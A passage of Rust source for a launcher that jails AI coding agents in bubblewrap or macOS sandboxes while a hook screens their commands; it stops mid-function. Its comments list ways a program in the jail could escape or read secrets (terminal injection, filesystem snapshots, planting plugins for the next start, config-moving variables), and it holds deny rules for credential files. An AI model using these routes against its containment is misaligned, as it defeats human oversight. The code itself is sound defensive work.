//! `innerwarden contain` - run an AI coding agent inside a filesystem/namespace
//! JAIL (Linux: bubblewrap; macOS: sandbox-exec) while the InnerWarden PreToolUse
//! HOOK stays active INSIDE it. Jail = walls (limit what the agent can touch);
//! guard = brain (screen every command it runs). Together: prevent + detect.
//!
//! This module is the PURE core: it parses the CLI, and from a set of host facts
//! (`JailInputs`, resolved by the thin `contain_io` adapter) it computes the exact
//! backend invocation - the bwrap argv on Linux, the SBPL profile on macOS - plus
//! the in-jail environment. No I/O here, so every wall is unit-testable.
//!
//! Security invariants baked in (asserted by tests, NOT optional):
//!   * `~/.config/innerwarden` is NEVER bound into the jail and is always
//!     SHADOWED (Linux tmpfs mask / macOS read+write deny) - the 0600 `llm-key`
//!     therefore cannot be read by the agent. The hook needs no config: blocking
//!     uses the rules embedded in the binary (`RuleEngine::load_embedded`).
//!   * The key is NEVER passed via env (the agent shares the hook's environment).
//!     In-jail LLM/notify enrichment is simply disabled; a `deny` still denies.
//!   * The jail gets only the variables a shell needs from the host
//!     environment (`env_goes_in`: `PATH`, `HOME`, `USER`, `LANG`, `LC_*`,
//!     `TERM`, the proxy settings, ...); the launcher takes every other one
//!     out, a credential under any name included; `--pass-env NAME` hands one
//!     in, for an agent that needs its own key.
//!     (The InnerWarden key is not one of these: it is read from the shadowed
//!     `~/.config/innerwarden`, never the environment.)
//!   * `.ssh` / `.aws` / `.gnupg` (and macOS Mail/Messages/Safari) are never
//!     exposed. Deny rules are emitted LAST (last-wins on both backends).
//!   * The backend binary is resolved from trusted absolute paths by the I/O
//!     layer, never `$PATH`.
//!   * On Linux every jail starts its programs under a seccomp filter
//!     (`innerwarden_agent_guard::seccomp`) where the host takes it: no
//!     `TIOCSTI` or `TIOCLINUX` into a terminal, no new btrfs or bcachefs
//!     subvolume or snapshot (one would copy the files the jail hides; one
//!     made before the jail started, in a folder it shows, still holds them),
//!     and with `--identity` no new user namespace and no joining one. A host
//!     that does not take it is told by a throwaway jail first, and the jail
//!     then runs without it and says what it runs without.
//!   * Every Linux jail drops every capability (`--cap-drop ALL`): a
//!     launcher run as root would otherwise hand its programs root's
//!     capabilities in the host's user namespace.

use std::path::{Path, PathBuf};

/// How the in-jail hook behaves. Default `Monitor` (records, never blocks) so a
/// user always starts safe; enforcement is an explicit opt-in.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Mode {
    Monitor,
    Enforce,
    BlockReview,
}

impl Mode {
    /// The hook flags this mode maps to (`block_review`, `monitor`) for
    /// `hook::install_hook` / `innerwarden hook`.
    pub fn hook_flags(&self) -> (bool, bool) {
        match self {
            Mode::Monitor => (false, true),
            Mode::Enforce => (false, false),
            Mode::BlockReview => (true, false),
        }
    }
}

/// Parsed `innerwarden contain` arguments (everything before `--`), plus the child
/// command (after `--`). Pure; the I/O layer canonicalizes `project` against cwd.
#[derive(Debug, Clone, PartialEq)]
pub struct ContainArgs {
    pub agent: String,
    pub mode: Mode,
    pub allow_net: bool,
    /// `--allow-net`: a Linux jail's programs may connect to every port, as
    /// before the factory profile limited them ([`connect_ports`]). OFF by
    /// default.
    pub any_port: bool,
    /// `--allow-port N`: one more port a Linux jail's programs may connect
    /// to over TCP, beside the ones the agent declares ([`connect_ports`]).
    pub allow_ports: Vec<u16>,
    /// `--allow-socket PATH`: each unix socket outside the jail its programs
    /// may connect to ([`AllowedSocket`]). Empty by default: a macOS jail
    /// reaches only the sockets in its own work and the system's resolver
    /// ([`macos_socket_rules`]), a Linux jail only those in the folders it
    /// shows.
    pub allow_sockets: Vec<AllowedSocket>,
    pub project: PathBuf,
    pub dry_run: bool,
    pub setup_only: bool,
    pub child: Vec<String>,
    pub extra_rw: Vec<PathBuf>,
    /// A profile's read-only paths: as the profile names them until the
    /// launcher screens them ([`screen_extra_paths`]), then each place the
    /// jail lays one at.
    pub extra_ro: Vec<PathBuf>,
    /// Linux: each place of `extra_ro` whose host folder is elsewhere, as
    /// `(where the jail lays it, the host folder)`: a read-only path reached
    /// through the person's own link (`~/.local` a link to another disk) is
    /// laid where the jail shows that folder. Empty for every other.
    pub extra_ro_sources: Vec<(PathBuf, PathBuf)>,
    /// macOS: each link on the way to a read-only path, kept in place as
    /// itself ([`macos_pins`]). Empty on Linux and without such a link.
    pub extra_ro_links: Vec<PathBuf>,
    /// Linux: each read-only path of the profile left out because the bwrap
    /// in use binds no folder from a descriptor ([`extra_not_held`]): the
    /// jail shows it, and its programs can write it. A profile that starts
    /// the jail only once the host admitted it does not start then
    /// ([`unheld_refused`]). Empty everywhere else.
    pub extra_ro_unheld: Vec<PathBuf>,
    pub deny_read: Vec<String>,
    /// `--identity`: write a launch record for this instance. OFF by default;
    /// off, the jail and its argv are exactly what they were before the flag.
    pub identity: bool,
    /// `--writable-user-bin`: the home's folders of programs in the
    /// person's `PATH` ([`user_bin_places`]) stay writable in a Linux
    /// jail, and the launcher says in one line what that lets a program in
    /// it do. OFF by default: they are read-only.
    pub writable_user_bin: bool,
    /// When an identified jail starts its command: a jail profile's `start`
    /// ([`apply_jail_profile`]); [`JailStart::Always`] without one.
    ///
    /// [`JailStart::Always`]: innerwarden_agent_guard::profiles::JailStart::Always
    pub start: innerwarden_agent_guard::profiles::JailStart,
    /// Paths under the home a jail profile hides (`hide_home`), joined to the
    /// home. Empty without one.
    pub hide_home: Vec<PathBuf>,
    /// `--agent openclaw`: every place beyond [`OPENCLAW_GUARD_PATHS`] from
    /// which OpenClaw loads code or instructions at its next start, in a place
    /// the jail shows writable ([`openclaw_discovered`], kept by
    /// [`openclaw_in_reach`]): each laid read-only over it. Empty for every
    /// other agent.
    pub openclaw_held: Vec<PathBuf>,
    /// `--pass-env NAME`: variables the person hands to the jail's command by
    /// name. Every other one [`env_goes_in`] does not let in is taken out of
    /// the jail's environment ([`env_kept_out`]).
    pub pass_env: Vec<String>,
}

/// One unix socket outside the jail its programs may connect to
/// (`--allow-socket`). Whoever talks to the daemon behind it runs or reads
/// outside the jail, as far as that daemon lets them: tmux runs a command,
/// docker starts a container, an ssh or gpg agent signs with the person's
/// keys.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AllowedSocket {
    /// As the person named it.
    pub named: PathBuf,
    /// Where it leads, as the launcher resolved it (the named path until
    /// then): the macOS sandbox matches a socket where it leads, and a Linux
    /// jail binds that socket at the named path.
    pub real: PathBuf,
}

/// PURE. The socket `--allow-socket` names: an absolute path. An abstract
/// socket (`@name`) cannot be let through one by one: a Linux jail keeps
/// every one made outside it out of reach ([`crate::jail_scope`]).
pub fn allowed_socket_of(value: Option<&String>) -> Result<AllowedSocket, ContainError> {
    match value {
        Some(path) if path.starts_with('@') => Err(ContainError::Unsupported(format!(
            "--allow-socket {path}: an abstract socket cannot be let into the jail one by one; \
             name a socket by its path"
        ))),
        Some(path) if Path::new(path).is_absolute() => Ok(AllowedSocket {
            named: PathBuf::from(path),
            real: PathBuf::from(path),
        }),
        _ => Err(ContainError::Unsupported(
            "--allow-socket takes the absolute path of one unix socket, \
             e.g. `--allow-socket /var/run/docker.sock`"
                .into(),
        )),
    }
}

#[derive(Debug, PartialEq, Eq)]
pub enum ContainError {
    UnknownAgent(String),
    NoCommand,
    Unsupported(String),
    UnknownFlag(String),
}

impl std::fmt::Display for ContainError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ContainError::UnknownAgent(a) => write!(
                f,
                "unsupported agent '{a}' (supported: {})",
                CONTAIN_AGENTS.join(", ")
            ),
            ContainError::NoCommand => write!(
                f,
                "no command to run - pass it after `--`, e.g. `innerwarden contain -- claude`"
            ),
            ContainError::Unsupported(m) => write!(f, "{m}"),
            ContainError::UnknownFlag(x) => write!(f, "unknown flag `{x}`"),
        }
    }
}

/// The agents `contain --agent` jails. `claude-code` (the default): the
/// guard is its PreToolUse hook. `openclaw`: the guard is OpenClaw's
/// `innerwarden-guard` plugin, which `agents connect openclaw` installs, and
/// the jail keeps OpenClaw's own folder ([`OPENCLAW_DIR`]).
pub const CONTAIN_AGENTS: [&str; 2] = ["claude-code", OPENCLAW_AGENT];

/// The agent type of OpenClaw ([`crate::openclaw_guard::AGENT`]).
pub const OPENCLAW_AGENT: &str = "openclaw";

/// OpenClaw's folder under the home: its state, config, plugins, hooks,
/// agents, sessions and workspace (`OPENCLAW_STATE_DIR`, default
/// `~/.openclaw`, in OpenClaw 2026.9.7's `docs/help/environment.md`). A jail
/// of `--agent openclaw` shows it writable: the gateway writes its sessions,
/// its databases and its workspace there.
pub(crate) const OPENCLAW_DIR: &str = ".openclaw";

/// What of [`OPENCLAW_DIR`] decides which code or instructions OpenClaw on
/// the host loads at its next start, and so whether the guard runs
/// (OpenClaw 2026.9.7's own documentation): its config (`openclaw.json`,
/// which wires the plugin and its mode); its global `.env`, read at every
/// start (a variable written there, `OPENCLAW_CONFIG_PATH` say, moves the
/// config; `docs/help/environment.md`); its plugins (`extensions`, the
/// guard's among them; `docs/gateway/config-extensions.md`); its managed
/// hooks (`hooks`; `docs/automation/hooks/configuration.md`); its managed
/// skills (`skills`; `docs/tools/skills.md`); and its old cron store
/// (`cron`, which `doctor --fix` imports;
/// `docs/automation/cron-jobs/managing-jobs.md`). A jail shows each
/// read-only over the writable folder, as a mount point of its own, so a
/// program in it can neither change, remove nor rename one, nor plant a
/// plugin, a hook or a skill for the next start. The workspaces' and the
/// agents' places are found per launch ([`openclaw_discovered`]). The
/// launcher makes each one that is not there (an empty `.env`, empty
/// folders) before the jail starts, never `openclaw.json`: without it the
/// guard is not wired, and the jail does not start. A settings change from
/// inside the jail is refused, and so is a config migration the gateway
/// would write at its start (`docs/gateway/configuration.md`).
pub(crate) const OPENCLAW_GUARD_PATHS: [&str; 6] = [
    "openclaw.json",
    ".env",
    "extensions",
    "hooks",
    "skills",
    "cron",
];

/// Of [`OPENCLAW_GUARD_PATHS`], the one the launcher makes as an empty file
/// where it is not there; it makes the others but the config as folders.
pub(crate) const OPENCLAW_GUARD_FILE: &str = ".env";

/// What OpenClaw loads from each of its workspaces (`<workspace>/...`):
/// plugins (`.openclaw/extensions`), hooks (`hooks`, with the config's
/// opt-in), and skills (`skills`, `.agents/skills`).
pub(crate) const OPENCLAW_WORKSPACE_PATHS: [&str; 4] = [".openclaw", "hooks", "skills", ".agents"];

/// The names an `--agent openclaw` launch never hands in with `--pass-env`,
/// by prefix: every `OPENCLAW_` variable and the older names (`CLAWDBOT_`,
/// `CLAWD_`, `MOLTBOT_`). OpenClaw 2026.9.7 documents `OPENCLAW_HOME`,
/// `OPENCLAW_STATE_DIR`, `OPENCLAW_CONFIG_PATH`, `OPENCLAW_WORKSPACE_DIR`,
/// `OPENCLAW_PROFILE`, `OPENCLAW_INCLUDE_ROOTS`, `OPENCLAW_GIT_DIR` and more
/// that move its state, config, profile or what it loads, and says an
/// undocumented one may come or go: a list of names would go stale, so the
/// whole namespace stays out. The launcher keeps each out of the jail
/// already ([`env_goes_in`]).
pub const OPENCLAW_ENV_PREFIXES: [&str; 4] = ["OPENCLAW_", "CLAWDBOT_", "CLAWD_", "MOLTBOT_"];

/// OpenClaw's own options that move its state away from [`OPENCLAW_DIR`]
/// (`--profile <name>`, `--dev`; `docs/cli/index.md` of 2026.9.7): a gateway
/// started with one reads a config the jail does not hold, with no guard
/// wired. A launch of `--agent openclaw` whose command holds one is refused.
pub const OPENCLAW_PLACE_OPTIONS: [&str; 2] = ["--profile", "--dev"];

/// The variable that turns off OpenClaw's automatic updates, set in every
/// jail of `--agent openclaw`: "Disable automatic update applies"
/// (`docs/help/environment.md` of 2026.9.7), the gateway's and a headless
/// node's (`docs/install/updating/automatic-updates.md`). A jail never
/// replaces the program the host runs.
pub const OPENCLAW_NO_AUTO_UPDATE: (&str, &str) = ("OPENCLAW_NO_AUTO_UPDATE", "1");

/// PURE. Why a launch of `agent` that hands `pass_env` in and runs `child`
/// is refused, or `None`: `--agent openclaw` with a variable of
/// [`OPENCLAW_ENV_PREFIXES`], or a command holding one of
/// [`OPENCLAW_PLACE_OPTIONS`].
pub fn openclaw_pass_env_refusal(
    agent: &str,
    pass_env: &[String],
    child: &[String],
) -> Option<String> {
    if agent != OPENCLAW_AGENT {
        return None;
    }
    if let Some(name) = pass_env.iter().find(|name| {
        OPENCLAW_ENV_PREFIXES
            .iter()
            .any(|prefix| name.starts_with(prefix))
    }) {
        return Some(format!(
            "refusing to start: --pass-env {name}: no OpenClaw variable is handed to its jail \
             (one moves its folder, config, profile or what it loads away from what the jail \
             holds read-only); start without it"
        ));
    }
    let option = child.iter().find(|arg| {
        OPENCLAW_PLACE_OPTIONS
            .iter()
            .any(|option| *arg == option || arg.starts_with(&format!("{option}=")))
    })?;
    Some(format!(
        "refusing to start: {option} moves OpenClaw's state away from ~/{OPENCLAW_DIR}, where \
         the jail holds the guard's wiring read-only; start OpenClaw without it"
    ))
}

/// PURE. Why `contain --agent openclaw` does not start on this OS, or
/// `None`: the jail of OpenClaw is a Linux jail in this version.
pub fn openclaw_os_refusal(agent: &str, macos: bool) -> Option<String> {
    (agent == OPENCLAW_AGENT && macos).then(|| {
        "--agent openclaw runs in a Linux jail in this version; on macOS, start OpenClaw \
            with the guard plugin (`agents connect openclaw`) and without a jail"
            .to_string()
    })
}

/// PURE. Why the jail of `--agent openclaw` planned from `input` does not
/// start, or `None`: OpenClaw's folder, or one of what of it wires the
/// guard ([`OPENCLAW_GUARD_PATHS`]), is not among the places the launcher
/// found there. Each is bound by name, never with `-try`: one left out would
/// be one a program in the jail could make for the next start.
fn openclaw_paths_refusal(input: &JailInputs) -> Option<String> {
    // A dry run makes nothing: the plan names what the real run makes.
    if input.args.agent != OPENCLAW_AGENT || input.args.dry_run {
        return None;
    }
    let dir = input.home.join(OPENCLAW_DIR);
    std::iter::once(dir.clone())
        .chain(OPENCLAW_GUARD_PATHS.iter().map(|name| dir.join(name)))
        .find(|path| !input.exists(path))
        .map(|path| {
            format!(
                "refusing to start: {} is not there; the jail of OpenClaw shows it read-only \
                    (`innerwarden agents connect openclaw` wires the guard)",
                path.display()
            )
        })
}

/// PURE. Why `contain --agent openclaw` does not start with OpenClaw's
/// folder at `dir` (`~/.openclaw` as named), or `None`. `link`: it is a
/// link (no mount pins a link, and a program in the jail could replace
/// what it leads to); `config`: `openclaw.json` is there as a file; `guard`:
/// the guard plugin is installed and its entry on (`agents connect
/// openclaw`). The jail holds the guard's wiring read-only; it never makes
/// it.
pub fn openclaw_dir_refusal(dir: &Path, link: bool, config: bool, guard: bool) -> Option<String> {
    let dir = dir.display();
    if link {
        return Some(format!(
            "refusing to start: {dir} is a link; the jail shows OpenClaw's own folder only \
                where it is"
        ));
    }
    if !config {
        return Some(format!(
            "refusing to start: {dir}/openclaw.json is not there; set OpenClaw up first \
                (`openclaw onboard`), then `innerwarden agents connect openclaw`"
        ));
    }
    if !guard {
        return Some(
            "refusing to start: InnerWarden's guard plugin is not wired in OpenClaw (or its \
                entry is turned off); run `innerwarden agents connect openclaw` first, so the              jail starts with the guard on"
                .to_string(),
        );
    }
    None
}

/// PURE. Every place beyond [`OPENCLAW_GUARD_PATHS`] from which OpenClaw
/// 2026.9.7 loads code or instructions at its next start, under `home`, as
/// the config (`openclaw.json`, read as JSON) and the folders found under
/// `~/.openclaw` say it:
///
/// * each workspace (`~/.openclaw/workspace`, each `~/.openclaw/workspace-<id>`
///   there, `agents.defaults.workspace`, its `<root>/<id>` for each agent
///   entry without a workspace of its own, and each
///   `agents.entries.<id>.workspace`; `docs/concepts/agent-workspace.md`),
///   with [`OPENCLAW_WORKSPACE_PATHS`] under it;
/// * each agent's workshop skills (`~/.openclaw/agents/<id>/agent/workshop-skills`,
///   for `main`, each agent folder there and each agent entry);
/// * the config's own load paths (`plugins.load.paths`,
///   `hooks.internal.load.extraDirs`, `skills.load.extraDirs`).
///
/// `agent_dirs` and `workspace_dirs` are the names of the folders found
/// in `~/.openclaw/agents` and of those named `workspace-*` in
/// `~/.openclaw`. A config with `$include` is refused: its included files
/// are confined to the config's folder, which the jail shows writable, and
/// a program in it would change the config for the next start
/// (`docs/help/environment.md`). So is a path that is not absolute after
/// `~/`. Sorted, each once.
pub fn openclaw_discovered(
    home: &Path,
    config_text: &str,
    agent_dirs: &[String],
    workspace_dirs: &[String],
) -> Result<Vec<PathBuf>, String> {
    use serde_json::Value;
    if config_text.contains("$include") {
        return Err(format!(
            "refusing to start: ~/{OPENCLAW_DIR}/openclaw.json uses $include, whose files sit \
             in the folder the jail shows writable; write the config in one file to jail OpenClaw"
        ));
    }
    let config: Value = serde_json::from_str(config_text).map_err(|_| {
        format!(
            "refusing to start: ~/{OPENCLAW_DIR}/openclaw.json is not plain JSON, so the jail \
             cannot find the workspaces and load paths it must hold read-only"
        )
    })?;
    let state = home.join(OPENCLAW_DIR);
    let path_of = |raw: &str| -> Result<PathBuf, String> {
        let path = match raw.strip_prefix("~/") {
            Some(rest) => home.join(rest),
            None if raw == "~" => home.to_path_buf(),
            None => PathBuf::from(raw),
        };
        if path.is_absolute() && plain_absolute(&path) {
            Ok(path)
        } else {
            Err(format!(
                "refusing to start: {raw:?} in ~/{OPENCLAW_DIR}/openclaw.json is not an absolute \
                 path with no . or .. step"
            ))
        }
    };
    let text_at = |pointer: &str| config.pointer(pointer).and_then(Value::as_str);
    let mut workspaces = vec![state.join("workspace")];
    workspaces.extend(
        workspace_dirs
            .iter()
            .filter(|name| name.starts_with("workspace-") && !name.contains('/'))
            .map(|name| state.join(name)),
    );
    let root = text_at("/agents/defaults/workspace")
        .map(path_of)
        .transpose()?;
    workspaces.extend(root.clone());
    let mut agents: Vec<String> = vec!["main".to_string()];
    agents.extend(agent_dirs.iter().cloned());
    if let Some(entries) = config.pointer("/agents/entries").and_then(Value::as_object) {
        for (id, entry) in entries {
            agents.push(id.clone());
            match entry.get("workspace").and_then(Value::as_str) {
                Some(own) => workspaces.push(path_of(own)?),
                None => workspaces.extend(root.as_ref().map(|root| root.join(id))),
            }
        }
    }
    let mut out: Vec<PathBuf> = Vec::new();
    for workspace in &workspaces {
        out.extend(
            OPENCLAW_WORKSPACE_PATHS
                .iter()
                .map(|name| workspace.join(name)),
        );
    }
    for id in agents {
        if id.is_empty() || id.contains('/') || id == "." || id == ".." {
            continue;
        }
        out.push(state.join("agents").join(id).join("agent/workshop-skills"));
    }
    for pointer in [
        "/plugins/load/paths",
        "/hooks/internal/load/extraDirs",
        "/skills/load/extraDirs",
    ] {
        for raw in config
            .pointer(pointer)
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .filter_map(Value::as_str)
        {
            out.push(path_of(raw)?);
        }
    }
    out.sort();
    out.dedup();
    Ok(out)
}

/// PURE. Of `held` ([`openclaw_discovered`]), the places a jail of
/// `project` under `home` shows writable, where a program in it could
/// plant something: under `~/.openclaw`, the project, or a home folder
/// every jail binds writable ([`writable_home_dirs`]). Any other place the
/// jail does not show, so nothing is planted there and nothing is bound.
pub fn openclaw_in_reach(held: &[PathBuf], home: &Path, project: &Path) -> Vec<PathBuf> {
    let state = home.join(OPENCLAW_DIR);
    held.iter()
        .filter(|path| {
            path.starts_with(&state)
                || path.starts_with(project)
                || writable_home_dirs()
                    .iter()
                    .any(|name| path.starts_with(home.join(name)))
        })
        .cloned()
        .collect()
}

/// The project-relative secret globs denied by default inside the jail.
pub const DEFAULT_DENY_READ: &[&str] = &[".env", ".env.*", "secrets/**"];

/// Parse the `contain` argument list. Pure + unit-testable. `project` defaults to
/// `"."` (the I/O layer resolves it to the real cwd).
pub fn parse_contain_args(argv: &[String]) -> Result<ContainArgs, ContainError> {
    let mut agent = String::from("claude-code");
    let mut mode = Mode::Monitor;
    let allow_net = true;
    let mut any_port = false;
    let mut allow_ports: Vec<u16> = Vec::new();
    let mut allow_sockets: Vec<AllowedSocket> = Vec::new();
    let mut project = PathBuf::from(".");
    let mut dry_run = false;
    let mut setup_only = false;
    let mut identity = false;
    let mut writable_user_bin = false;
    let mut deny_read: Vec<String> = DEFAULT_DENY_READ.iter().map(|s| s.to_string()).collect();
    let mut pass_env: Vec<String> = Vec::new();
    let extra_rw: Vec<PathBuf> = Vec::new();
    let extra_ro: Vec<PathBuf> = Vec::new();

    let mut it = argv.iter();
    let mut child: Vec<String> = Vec::new();
    while let Some(a) = it.next() {
        match a.as_str() {
            "--" => {
                child = it.cloned().collect();
                break;
            }
            "--agent" => agent = it.next().cloned().unwrap_or_default(),
            "--project" => {
                project = it.next().map(PathBuf::from).unwrap_or(project);
            }
            "--monitor" => mode = Mode::Monitor,
            "--enforce" => {
                if mode != Mode::BlockReview {
                    mode = Mode::Enforce;
                }
            }
            "--block-review" => mode = Mode::BlockReview,
            "--allow-net" => any_port = true,
            "--allow-port" => match it.next().and_then(|port| port.parse::<u16>().ok()) {
                Some(port) if port != 0 => allow_ports.push(port),
                _ => {
                    return Err(ContainError::Unsupported(
                        "--allow-port takes one TCP port from 1 to 65535, e.g. `--allow-port 11434`"
                            .into(),
                    ))
                }
            },
            "--allow-socket" => allow_sockets.push(allowed_socket_of(it.next())?),
            "--no-net" => {
                return Err(ContainError::Unsupported(
                    "--no-net (network lockdown) is a v2 feature; v1 shares the host network so the agent, the hook, and git keep working".into(),
                ))
            }
            "--deny-read" => {
                if let Some(g) = it.next() {
                    deny_read.push(g.clone());
                }
            }
            "--pass-env" => match it.next() {
                Some(name) if !name.is_empty() && !name.contains('=') => {
                    pass_env.push(name.clone())
                }
                _ => {
                    return Err(ContainError::Unsupported(
                        "--pass-env takes the name of one variable, e.g. `--pass-env ANTHROPIC_API_KEY`"
                            .into(),
                    ))
                }
            },
            "--dry-run" => dry_run = true,
            "--setup" => setup_only = true,
            WRITABLE_USER_BIN_FLAG => writable_user_bin = true,
            innerwarden_agent_guard::identity::IDENTITY_FLAG => identity = true,
            other if other.starts_with('-') => {
                return Err(ContainError::UnknownFlag(other.to_string()))
            }
            // A bare (non-flag) token also starts the child command, so
            // `innerwarden contain claude` works without an explicit `--`.
            other => {
                child.push(other.to_string());
                child.extend(it.cloned());
                break;
            }
        }
    }

    if !CONTAIN_AGENTS.contains(&agent.as_str()) {
        return Err(ContainError::UnknownAgent(agent));
    }
    if let Some(why) = openclaw_pass_env_refusal(&agent, &pass_env, &child) {
        return Err(ContainError::Unsupported(why));
    }
    if child.is_empty() && !setup_only {
        return Err(ContainError::NoCommand);
    }

    Ok(ContainArgs {
        agent,
        mode,
        allow_net,
        any_port,
        allow_ports,
        allow_sockets,
        project,
        dry_run,
        setup_only,
        child,
        extra_rw,
        extra_ro,
        extra_ro_sources: Vec::new(),
        extra_ro_links: Vec::new(),
        extra_ro_unheld: Vec::new(),
        deny_read,
        identity,
        writable_user_bin,
        start: innerwarden_agent_guard::profiles::JailStart::Always,
        hide_home: Vec::new(),
        openclaw_held: Vec::new(),
        pass_env,
    })
}

/// The variables of the launcher's environment the jail's command gets
/// without being asked: what a shell and its programs need to run. Every
/// other one stays out unless `--pass-env NAME` hands it in. Also in: every
/// `LC_*` locale variable, its value as it is, and the proxy settings
/// ([`PROXY_NAMES`], in either case), where they are set ([`env_goes_in`]).
pub const ENV_ALLOWED: &[&str] = &[
    "PATH",
    "HOME",
    "USER",
    "LOGNAME",
    "SHELL",
    "LANG",
    "TERM",
    "TZ",
    "TMPDIR",
    "COLORTERM",
];

/// The proxy settings that go in, by their exact names, in capitals or in
/// lowercase. Not every name ending in `_PROXY`: a secret under one
/// (`CREDS_PROXY`) reached the jail when the ending was enough.
pub const PROXY_NAMES: &[&str] = &[
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "FTP_PROXY",
    "ALL_PROXY",
    "NO_PROXY",
];

/// How [`env_said`] and the help name what goes in without `--pass-env`.
pub const ENV_ALLOWED_WORDS: &str =
    "PATH, HOME, USER, LOGNAME, SHELL, LANG, LC_*, TERM, TZ, TMPDIR, COLORTERM and the proxy settings";

/// PURE. Whether the variable `name` reaches the jail's command: one of
/// [`ENV_ALLOWED`], a locale `LC_*`, a proxy setting, or one passed by its
/// exact name with `--pass-env`.
pub fn env_goes_in(name: &std::ffi::OsStr, pass: &[String]) -> bool {
    let bytes = name.as_encoded_bytes();
    ENV_ALLOWED.iter().any(|kept| bytes == kept.as_bytes())
        || (bytes.starts_with(b"LC_") && bytes.len() > 3)
        || PROXY_NAMES.iter().any(|proxy| {
            bytes == proxy.as_bytes() || bytes == proxy.to_ascii_lowercase().as_bytes()
        })
        || pass.iter().any(|kept| name == kept.as_str())
}

/// PURE. The names in `names` (the launcher's environment) the jail's command
/// does not get, sorted: every one [`env_goes_in`] leaves out, except those
/// the launch sets itself (`set_by_launch`, the jail's own `IW_*`). An
/// allow list: a secret under a name no pattern knows (a `DATABASE_URL`
/// holding a password, `STRIPE_SK`) reached the jail when only the names
/// that looked like a credential were taken out.
pub fn env_kept_out<I>(names: I, pass: &[String], set_by_launch: &[&str]) -> Vec<std::ffi::OsString>
where
    I: IntoIterator<Item = std::ffi::OsString>,
{
    let mut out: Vec<std::ffi::OsString> = names
        .into_iter()
        .filter(|name| {
            !env_goes_in(name, pass) && !set_by_launch.iter().any(|set| name.as_os_str() == *set)
        })
        .collect();
    out.sort();
    out.dedup();
    out
}

/// What the launcher says of the variables it kept out of the jail's
/// environment, by name only (never a value); `None` when there were none.
pub fn env_said(kept_out: &[std::ffi::OsString]) -> Option<String> {
    if kept_out.is_empty() {
        return None;
    }
    let names: Vec<String> = kept_out
        .iter()
        .map(|name| name.to_string_lossy().into_owned())
        .collect();
    Some(format!(
        "  variables kept out of the jail's environment: {} (only {ENV_ALLOWED_WORDS} go in; pass one in with --pass-env NAME).",
        names.join(", ")
    ))
}

/// Which of the jail settings a profile also sets were given on the command
/// line: those win over the profile.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct JailFlagsGiven {
    pub project: bool,
}

/// PURE. Which jail flags `argv` (the `contain` arguments) gives before the
/// command starts.
pub fn jail_flags_given(argv: &[String]) -> JailFlagsGiven {
    let mut given = JailFlagsGiven::default();
    let mut it = argv.iter();
    while let Some(arg) = it.next() {
        match arg.as_str() {
            "--" => break,
            "--project" => given.project = true,
            // Flags that take a value: skip it, it is not a flag.
            "--agent" | "--deny-read" | "--pass-env" => {
                it.next();
            }
            other if !other.starts_with('-') => break,
            _ => {}
        }
    }
    given
}

/// PURE. Apply a type's jail profile to parsed `contain --identity` arguments.
///
/// The profile's project is used only when `--project` was not given; its
/// read-only paths are added; its hidden globs are added to the defaults and
/// to any `--deny-read` (hiding more is never undone by a flag); its hidden
/// home paths are joined to `home`; and it says when the jail starts. A `~/`
/// path is under `home`. The I/O layer then finds where each read-only path
/// leads and through which links ([`screen_extra_paths`]), so a link a
/// program in a jail can change never puts another place behind an allowed
/// name.
pub fn apply_jail_profile(
    args: &mut ContainArgs,
    jail: &innerwarden_agent_guard::profiles::JailProfile,
    given: JailFlagsGiven,
    home: &Path,
) {
    let place = |path: &str| match path.strip_prefix("~/") {
        Some(rest) => home.join(rest),
        None => PathBuf::from(path),
    };
    if !given.project {
        if let Some(project) = &jail.project_rw {
            args.project = place(project);
        }
    }
    for path in &jail.extra_ro {
        let path = place(path);
        if !args.extra_ro.contains(&path) {
            args.extra_ro.push(path);
        }
    }
    for glob in &jail.deny_read {
        if !args.deny_read.contains(glob) {
            args.deny_read.push(glob.clone());
        }
    }
    for path in &jail.hide_home {
        let path = home.join(path);
        if !args.hide_home.contains(&path) {
            args.hide_home.push(path);
        }
    }
    args.start = args.start.max(jail.start());
}

/// What the launcher found on the host at an extra path of a jail (a
/// profile's `extra_ro`, and `extra_rw`), every link on the way followed
/// and each one kept ([`screen_extra_paths`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ExtraFound {
    /// Not a plain absolute path: relative, or with `..` in it.
    NotPlain,
    /// Nothing is there (bwrap would skip it).
    Missing,
    /// The links on the way loop, or one of them cannot be read.
    Loop,
    /// Something is there: where the path leads with every link followed,
    /// and each link followed on the way, as found on the host (the folder
    /// it sits in with every link before it followed), in the order they
    /// were followed.
    Found {
        leads_to: PathBuf,
        links: Vec<PathBuf>,
    },
}

/// An absolute path made only of the root and plain names, no `..`.
pub(crate) fn plain_absolute(path: &Path) -> bool {
    path.is_absolute()
        && path.components().all(|component| {
            matches!(
                component,
                std::path::Component::RootDir
                    | std::path::Component::Prefix(_)
                    | std::path::Component::Normal(_)
            )
        })
}

/// What [`screen_extra_paths`] knows of the jail.
#[derive(Debug, Clone, Copy)]
pub struct ExtraJail<'a> {
    /// Each host folder the jail shows, as `(where the jail shows it, where
    /// its host path leads)` ([`PlaceFacts::shown`]), its read-only paths
    /// left out.
    pub shown: &'a [(PathBuf, PathBuf)],
    /// The host folders a program in the jail can write, as named and as
    /// they lead ([`PlaceFacts::writable`]).
    pub writable: &'a [PathBuf],
    /// The jail is macOS's sandbox, which lets its programs read everywhere:
    /// a read-only path there only denies writing.
    pub macos: bool,
    /// Linux: the bwrap in use binds a place from a descriptor
    /// (`--ro-bind-fd`, `--bind-fd`), so the jail can hold a path in place
    /// that a program in a jail could change ([`JailInputs::bind_fds`]).
    pub binds_fds: bool,
}

/// The way an extra path is named in what the launcher says of `link` on
/// it: the path itself, or a folder on the way to it.
fn named_on_the_way(path: &Path, link: &Path) -> String {
    if link == path {
        printable(link)
    } else {
        format!(
            "{} (on the way to the extra path {})",
            printable(link),
            printable(path)
        )
    }
}

/// Said of a read-only path left out because `link`, the path itself or a
/// folder on the way to it, is a link a program in a jail can change, and
/// the jail shows nothing else of where it leads: following it could show
/// any place the program chose.
pub fn extra_link_left(path: &Path, link: &Path) -> String {
    format!(
        "{} is a link in a folder a program in the jail can write, and the jail shows \
         nothing else of where it leads: the jail does not follow it, and starts without \
         the extra path; list the real folder instead",
        named_on_the_way(path, link)
